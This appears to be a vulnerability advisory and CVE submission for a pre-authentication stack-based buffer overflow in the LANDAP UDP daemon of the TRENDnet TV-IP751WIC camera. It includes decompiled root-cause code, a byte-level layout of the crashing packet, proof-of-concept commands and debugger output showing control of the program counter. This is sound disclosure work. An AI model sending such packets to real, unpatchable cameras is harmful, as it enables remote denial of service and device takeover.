# [CVE-2026-156589] TRENDnet TV-IP751WIC 1.03.03 Stack-Based Buffer Overflow

## VulDB Submission Fields

- Vendor: TRENDnet
- Product: TV-IP751WIC
- Version or Commit: 1.03.03
- Vulnerability: Stack-Based Buffer Overflow (CWE-121)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/trendnet-tv-ip751wic/01-landap-auth-base64-stack-overflow
- Description:

```
A stack-based buffer overflow vulnerability was discovered in TRENDnet TV-IP751WIC firmware v1.03.03. The flaw is in the LANDAP discovery/configuration daemon lanconfig (/bin/lanconfig, UDP port 62976). When a LANDAP request with opcode 0xA2-0xDF arrives, landap_authentication() decodes the attacker-supplied Base64 administrator-ID field at packet offset 0x16 by calling Base64_Decode(), which writes the decoded bytes into a fixed 64-byte stack buffer without any output-bounds check. A single unauthenticated UDP packet whose Base64 field decodes to 512 bytes overwrites the saved return address, giving the attacker direct control of the program counter (confirmed PC=0x41414141 with a 0x41-pattern payload). The MIPS32 little-endian target has no stack canary and no ASLR, so return-oriented programming yields remote code execution as the root-privileged daemon. Reproduction: python3 poc.sh <host> 62976 512 -> the lanconfig process dies with SIGSEGV (qemu/observed: "Segmentation fault, core dumped"); a benign 88-byte payload returns a normal authentication-failure LANDAP reply and the process stays alive. Exploitation requires only LAN reachability of UDP port 62976; no credentials are needed because the overflow happens inside the authentication routine itself. A crash-only variant is a remote unauthenticated denial of service against the device management daemon. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The LANDAP daemon `lanconfig` of the TRENDnet TV-IP751WIC cloud camera (firmware 1.03.03, the final
release for this EOL product) trusts attacker-controlled length information when decoding the
administrator identity of a LANDAP request. The decoding routine `Base64_Decode()` performs an
unbounded write into a 64-byte stack buffer of `landap_authentication()`. The saved return address
is overwritten and program control is transferred to an attacker-chosen address.

### Affected Product and Firmware

- TRENDnet TV-IP751WIC (H/W V1.0R), firmware v1.03.03 (2015-10-12, latest/final)
- Firmware image SHA-256: dff0aca30a4796ae40b471cf389048288cebc6ccb66c95efe9fcc24705a5cb20
- Component: `/bin/lanconfig` (Alpha Networks LANDAP UDP daemon), MIPS32 little-endian

### Vulnerability Details and Root Cause

`lanconfig` binds `0.0.0.0:62976/udp` (`main()` -> `ipd_setup_socket(fd, 0, 0xF600)`). Every incoming
datagram is handled by `ipd_rcv()`. After magic (`0xFDFD`) and destination-MAC checks, a request with
LANDAP opcode in `0xA2..0xDF` is passed to `landap_authentication()` before command dispatch:

```c
undefined4 landap_authentication(int pkt) {
  undefined1 auStack_98[64];   /* admin-ID destination, 64 bytes on stack */
  undefined1 auStack_58[64];   /* password destination, 64 bytes on stack */
  ...
  len = strlen(pkt + 0x16);                          /* unbounded, packet may hold 6000 bytes */
  local_10 = Base64_Decode(pkt + 0x16, len, auStack_98);   /* no bound on output */
  ...
  len = strlen(pkt + 0x56);
  local_10 = Base64_Decode(pkt + 0x56, len, auStack_58);   /* same defect */
```

`Base64_Decode(src, srclen, dst)` decodes standard Base64 and writes up to `3/4 * srclen` bytes to
`dst`; it contains no knowledge of the destination size. With a datagram of a few hundred bytes the
decoded fields exceed the 64-byte stack buffers and overwrite adjacent stack locals and the saved
return address of `landap_authentication()`. Authentication state is irrelevant: the corruption
happens while the credentials are being verified, so no valid credential is ever required.

### Reachability and Authentication

- Network: any host that can send UDP to the camera on port 62976 (adjacent LAN by default).
- Authentication: none (pre-authentication). The only gate before the vulnerable code is the
  LANDAP header check (magic bytes `FD FD`, opcode 0xA2-0xDF, destination MAC unicast-to-device
  or broadcast `FF:FF:FF:FF:FF:FF`), all fully controlled by the attacker.

### Proof of Concept and Reproduction

`poc.sh` (this directory) sends one UDP datagram:

```
FD FD                       LANDAP magic
00 01                       sequence id
A2 00                       opcode 0xA2 (authenticated command -> triggers landap_authentication)
FF FF FF FF FF FF           destination MAC = broadcast (passes the MAC filter)
00 11 22 33 44 55           source MAC
00 00 00 00                 padding to offset 0x16
<Base64 of N * 0x41> 00     admin-ID field, decoded length N (default 512)
```

1. Start the device (or an instrumented rehosting of `/bin/lanconfig`) and confirm the daemon
   listens on UDP 62976 (`netstat -uln | grep 62976`).
2. Control group: `python3 poc.sh <host> 62976 88`
   - The daemon answers with a normal LANDAP error reply
     (`eefe0001a200...02` = opcode 0xA2, status 02 "authentication failed") and keeps running.
3. Attack: `python3 poc.sh <host> 62976 512`
   - The daemon terminates with SIGSEGV ("Segmentation fault - core dumped").
4. Under a debugger (qemu `-g`, gdb-multiarch, `set architecture mips`) the fault state is:

```
Program received signal SIGSEGV, Segmentation fault.
0x41414141 in ?? ()
pc: 0x41414141        <- fully attacker-controlled
ra: 0x41414141        <- saved return address overwritten
```

The PoC only crashes the process (non-destructive); it does not modify configuration or flash.

### Observed Results and Evidence

- Reliable process death on every run with a 512-byte decoded payload (reproduced 3+ times on a
  fresh instance each time, both with and without debugger attached).
- Saved-return-address control demonstrated (PC = RA = 0x41414141 from the 0x41 pattern).
- Benign payload (88 decoded bytes) produces the regular authentication-failure reply, proving
  the request path reaches the real LANDAP authentication logic of the firmware binary.

### Security Impact

- Pre-authentication remote code execution as root: the target is MIPS32 little-endian with no
  stack canary, no ASLR and a large executable base (0x400000), making return-oriented
  programming straightforward once the return address is controlled.
- Pre-authentication remote denial of service: a single UDP packet kills the daemon that provides
  device discovery and configuration.
- The same `Base64_Decode()` helper is also used with the same unchecked pattern in
  `landap_verify_userpassword()` and `landap_change_idpassword()` (offsets 0x16/0x56/0x96/0xd6),
  so all credential fields of the LANDAP protocol share this defect.

### CWE and CVSS

- CWE-121 Stack-based Buffer Overflow (write variant CWE-787)
- CVSS 3.1: AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)

### Related CVEs / Novelty Analysis

TRENDnet TV-IP751WIC firmware 1.03.03 already has three published CVEs, all in the `alphapd` web
server component: CVE-2026-76583 (command injection, set_time), CVE-2026-76584 and CVE-2026-75877
(buffer overflows via HTTP CGI). This finding is a different component (the `lanconfig` LANDAP
daemon), a different protocol (UDP 62976 instead of HTTP) and a different root cause
(unbounded Base64 decoding in the authentication routine). No public advisory covers `lanconfig`
or the LANDAP protocol of this product.

### Suggested Remediation

Pass the destination-buffer size to `Base64_Decode()` and reject overlong identity/password fields
before decoding (the firmware already knows the limits: admin ID <= 12 chars, password <= 16 chars,
enforced only after decoding in `landap_change_idpassword`). As the product is EOL, restrict or
block UDP port 62976 at the network boundary.

### Disclosure Status

- Discovered and verified on firmware 1.03.03 (final release) in an isolated lab
  environment (firmware rehosting). Vendor notification completed through the
  coordinated disclosure process. The vulnerability is tracked as
  CVE-2026-156589 (VDB-462551).
